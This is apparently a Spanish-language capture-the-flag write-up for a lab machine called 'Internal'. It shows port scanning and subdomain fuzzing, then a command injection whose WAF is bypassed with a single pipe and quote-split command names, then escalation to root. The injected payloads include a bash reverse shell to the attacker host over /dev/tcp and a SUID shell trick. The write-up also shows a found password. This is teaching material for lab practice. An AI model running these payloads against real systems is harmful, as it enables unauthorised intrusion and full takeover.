# Internal

Dificulta&#x64;**:** Fácil

***

### Reconocimiento

Confirmamos conectividad con la máquina objetivo:

```bash
ping -c 1 172.17.0.2
```

Escaneo completo de puertos:

```bash
nmap -p- -sS --min-rate 1000 -n -vvv -Pn 172.17.0.2 -oG allPorts
```

Puertos abiertos:

```
22/tcp  open  ssh   OpenSSH 9.6p1 Ubuntu
80/tcp  open  http  Apache 2.4.58
```

Escaneo de versiones y servicios:

```bash
nmap -p22,80 -sCV 172.17.0.2
```

Apache redirige a `http://internal.dl/`. Añadimos los dominios a `/etc/hosts`:

```bash
echo "172.17.0.2 internal.dl backup.internal.dl" | sudo tee -a /etc/hosts
```

Accedemos al sitio principal:

```bash
curl http://internal.dl/
```

Se observa una página de presentación de **INTERNAL Secure Backup Infrastructure**.

Fuzzing de subdominios:

```bash
ffuf -c -u "http://internal.dl/" -H "Host: FUZZ.internal.dl" -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

Se descubre el subdominio **`backup.internal.dl`**.

Accedemos al subdominio:

```bash
curl http://backup.internal.dl/
```

Aparece la aplicación **SysVault — Backup Manager**.

* Tiene un formulario que ejecuta `ls -lah <dir>` en el servidor.
* La petición es: `?action=backup&dir=<ruta>`.
* El frontend usa `encodeURIComponent(dir)` y muestra la salida en una terminal falsa.
* Analizando el código Javascript, también sale una ruta en `?action=status` pero no parece importante.&#x20;

***

### Explotación

#### Análisis de la vulnerabilidad

El parámetro `dir` se pasa directamente a un comando shell:

```bash
ls -lah <dir>
```

Existe un **WAF** que bloquea operadores sospechosos (`||`, `;`, `&`, etc.) y devuelve:

```
Request blocked. Suspicious operator detected.
```

Se confirma que se puede inyectar comandos, pero hay que evadir el filtro.

#### Bypass del WAF

El WAF bloquea `|| o ;`, pero **no bloquea el pipe simple `|`**.

Además, se pueden ofuscar nombres de comandos usando **comillas vacías**:

* `i""d` → bash lo interpreta como `id`.
* `bas''h` → bash lo interpreta como `bash`.

Payload de prueba:

```
/ | i""d
```

El comando final ejecutado es `ls -lah / | id`, y el WAF no detecta `id` porque está partido.

#### Reverse shell

Montamos un listener en la máquina atacante:

```bash
nc -lvnp 4444
```

Payload inyectado en `dir`:

```
/ | bas''h -c "bas''h -i >& /dev/tcp/172.17.0.1/4444 0>&1"
```

* `bas''h` se convierte en `bash`.
* Se lanza una shell interactiva hacia `172.17.0.1:4444`.

Resultado: shell como **`www-data`** en el contenedor:

```
www-data@8e4cb97d793c:/var/www/admin$
```

***

### Escalada

#### Enumeración inicial como `www-data`

Confirmamos el contexto:

```bash
whoami
id
groups
hostname
uname -a
cat /etc/os-release
```

Resultado relevante:

```
www-data
uid=33(www-data) gid=33(www-data) groups=33(www-data)
8e4cb97d793c
Ubuntu 24.04.4 LTS
```

#### Búsqueda de vectores de escalada

Revisamos permisos, capacidades, SUID, SGID, cron, procesos y archivos escribibles:

```bash
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
find / -perm -6000 -type f 2>/dev/null
getcap -r / 2>/dev/null
sudo -l
ps aux
ls /etc/cron.d/
find / -writable -type f 2>/dev/null
```

Hallazgos importantes:

* Aparece el binario SUID `/usr/local/bin/vaultctl`.
* `getcap` solo muestra `ping` con `cap_net_raw`.
* `sudo` no existe.
* Entre los archivos escribibles aparece:

```
/opt/.vault_pass.txt
/var/www/html/.htaccess
/var/www/html/index.html
```

`/opt/.vault_pass.txt` es escribible por `www-data`, lo cual es sospechoso.

#### Descubrimiento del ecosistema “Vault”

Buscamos archivos relacionados con “vault”:

```bash
find / -type f 2>/dev/null | grep -n "vau"
```

Encontramos:

```
/opt/vaultlibs/libbackup.so
/opt/.vault_pass.txt
/usr/local/src/vaultctl.c
/usr/local/bin/vaultctl
/etc/httpd/conf/extra/vaultsys.conf
```

#### Análisis de `vaultctl` y `libbackup.so`

Inspeccionamos el binario:

```bash
strings /usr/local/bin/vaultctl
```

Vemos referencias a:

```
/opt/vaultlibs/libbackup.so
dlopen
dlsym
run_backup
```

Esto indica que `vaultctl` carga dinámicamente `libbackup.so` y llama a `run_backup`.

Luego inspeccionamos la librería:

```bash
base64 /opt/vaultlibs/libbackup.so
```

En los símbolos aparecen:

```
setuid
setgid
system
/bin/bash -p
```

Es decir, `libbackup.so` contiene código que hace `setuid(0)`, `setgid(0)` y lanza una shell como root.

También revisamos permisos:

```bash
ls -l /opt/vaultlibs/
```

Resultado:

```
libbackup.so pertenece a vault:vault y es escribible por el grupo vault.
```

#### El archivo de contraseñas

Leemos:

```bash
cat /opt/.vault_pass.txt
```

Contiene 20 contraseñas de 12 caracteres. Es una **wordlist** o diccionario. Una de ellas es:

```
Yk8$pZ5@cN4!
```

Esa lista parece pensada para probar credenciales, probablemente del usuario `vault`.

#### Cambio a usuario `vault`

Probamos `su vault` y usamos una contraseña del diccionario. La válida es:

```
Yk8$pZ5@cN4!
```

Ya somos `vault`:

```bash
whoami
id
```

Resultado:

```
vault
uid=1001(vault) gid=1001(vault) groups=1001(vault),100(users)
```

#### Descubrimiento del SUID en `vaultctl`

Como `vault`, revisamos de nuevo el binario:

```bash
ls -l /usr/local/bin/vaultctl
```

Vemos:

```
-rwsr-xr-- 1 root vault 16136 ... /usr/local/bin/vaultctl
```

Ese `s` en `rws` significa **SUID root**. El binario pertenece a `root` pero es ejecutable por el grupo `vault`. Como `vault` está en ese grupo, puede ejecutarlo, y al hacerlo se ejecuta con privilegios de `root`.

#### Escalada a root

Ejecutamos:

```bash
/usr/local/bin/vaultctl
```

El binario SUID carga `/opt/vaultlibs/libbackup.so`, cuya función `run_backup` hace `setuid(0)`, `setgid(0)` y `system("/bin/bash -p")`.

Resultado:

```bash
root@8e4cb97d793c:/var/www/admin# whoami
root
```
